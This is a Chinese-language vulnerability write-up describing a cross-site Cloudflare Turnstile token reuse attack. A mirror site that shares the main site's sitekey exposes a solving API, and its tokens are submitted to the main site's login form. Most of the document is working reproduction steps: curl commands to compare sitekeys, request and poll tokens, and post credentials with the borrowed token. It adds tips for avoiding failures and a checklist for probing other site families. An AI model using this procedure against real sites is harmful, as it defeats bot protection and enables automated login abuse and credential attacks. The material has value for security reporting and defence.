# Cloudflare Turnstile 跨站 token 冒用（镜像站服务端求解 API）

## 场景
主站 A 用 Cloudflare Turnstile 保护登录/注册页；同族镜像（或白标）站 B 与 A 复用同一份前端静态资源与**同一个 sitekey**，
且 B 把「服务端代解 Turnstile」做成了公开 HTTP API。因为 Turnstile 的服务端 siteverify 只校验
`secret + response`（及可选 action/hostname，站点通常不配 hostname 绑定），
**B 用同一 sitekey 解出来的 token 就是 A 的有效 token**。于是 A 的人机校验闸门可被完全绕过，
后续只剩业务侧的图形码/短信/2FA。

## 前置条件
1. A 与 B 的 Turnstile sitekey 逐字相同（B 常是 A 的镜像/白标部署，共用静态资源）。
2. B 暴露服务端求解接口，典型形态：
   - `POST /api/turnstile/request` → `{ok:true, request_id:"..."}`
   - `GET  /api/turnstile/poll?source=<action>&id=<request_id>` → `{ok:true,status:"ready",token:"1.3..."}`
   - 同族变体：`/api/captcha/*`、`/api/solve`、`/api/verify` 等。
3. 能拿到 A 表单的防伪字段（匿名 GET 即可）：`csrfmiddlewaretoken`、`captcha_nonce`。
4. 已具备通过 A 第二道闸的能力（本例为算术图形码；另有 2FA/短信等）。

## 复现步骤

### 0) 确认 sitekey 复用
```bash
curl -sS "https://<MAIN>/auth/"   | grep -o 'data-sitekey="[^"]*"' | sort -u
curl -sS "https://<MIRROR>/"      | grep -o 'data-sitekey="[^"]*"' | sort -u
# 两行输出必须完全一致；同时记下主站组件的 data-action（login/register）
```

### 1) 向镜像申请求解
```bash
curl -sS -X POST "https://<MIRROR>/api/turnstile/request" \
  -H 'Content-Type: application/json' \
  -d '{"sitekey":"<SITEKEY>","source":"login"}'
# {"ok":true,"request_id":"84448901488"}
```

### 2) 轮询取 token
```bash
curl -sS "https://<MIRROR>/api/turnstile/poll?source=login&id=<request_id>"
# {"ok":true,"status":"ready","token":"1.3BdNL3jqBEN..."}
# token 由 Cloudflare 真实签发、主站同 sitekey 通用；单次有效，取到后立刻用
```

### 3) 提交主站
```bash
curl -sS -i -b jar.txt -c jar.txt -X POST "https://<MAIN>/auth/" \
  --data-urlencode "csrfmiddlewaretoken=<csrf>" \
  --data-urlencode "login=<user>" \
  --data-urlencode "password=<pass>" \
  --data-urlencode "captcha=<算术码答案>" \
  --data-urlencode "captcha_nonce=<nonce>" \
  --data-urlencode "cf-turnstile-response=<token>"
```

原始请求（等价形态）：
```http
POST /auth/ HTTP/1.1
Host: <MAIN>
Content-Type: application/x-www-form-urlencoded

csrfmiddlewaretoken=<csrf>&login=<user>&password=<pass>&captcha=999&captcha_nonce=<nonce>&cf-turnstile-response=<token>
```

### 4) 阴性对照（必做）
去掉 `cf-turnstile-response` 重发同一请求：
```
POST /auth/ → 302 Location=/auth/
GET  /auth/ → 页内文本 "Security check is not ready. Please wait a moment and try again."
```

## 判据
- **成立**：带镜像 token 的请求不再被 Turnstile 拦（HTTP 200 / 无 Location / 页面报错位置从「Turnstile 未完成」推进到图形码或凭据层），
  而同一时刻无 token 的对照被上述文案/302 挡住。**两个条件同时满足**才算跨站签发 token 生效。
- **不成立**：镜像返回 token 但主站仍回「Security check is not ready」→ 说明 sitekey 不同、action/hostname 被绑定、或镜像 token 池不属于该 sitekey。
- 只拿到 token 不算漏洞成立，必须做提交+阴性对照。

## 常见失败原因
1. `source` 参数与前端 `data-action` 不一致（login/register/signup 分池）→ poll 永远非 ready 或 token 不被接受。
2. token 单次有效且短时效：取完立刻提交，不要缓存重放。
3. 镜像与主站已拆分为不同 sitekey（改版/白标分离）→ 整条链失效，先做步骤 0。
4. 出口代理污染：代理页会把挑战页当业务响应，误判阳性；固定出口并用 `--noproxy '*'` 或平台记录代理，逐条比对 HTTP 码与响应体。
5. 把第一道闸当终点：Turnstile 通过 ≠ 登录成功，后面还有图形码/短信/2FA/设备指纹；报告要写清「人机校验绕过」而非「账号接管」。
6. 轮询接口有速率/并发限制，连续 request 会被限流，需串行 + 重试退避。

## 通用化试探清单
对站群/白标/镜像目标，优先抓：
- 前端 HTML/JS 里的 `data-sitekey`、`cf_turnstile_key`、`turnstileKey`；
- 镜像站的 `/api/turnstile/`、`/api/captcha/`、`/api/solve`、`/api/verify`、`/api/2captcha` 类路径；
- 两站 sitekey 相同即尝试 token 跨站复用；即使镜像接口只对自家域名开放，返回的 token 依然通用。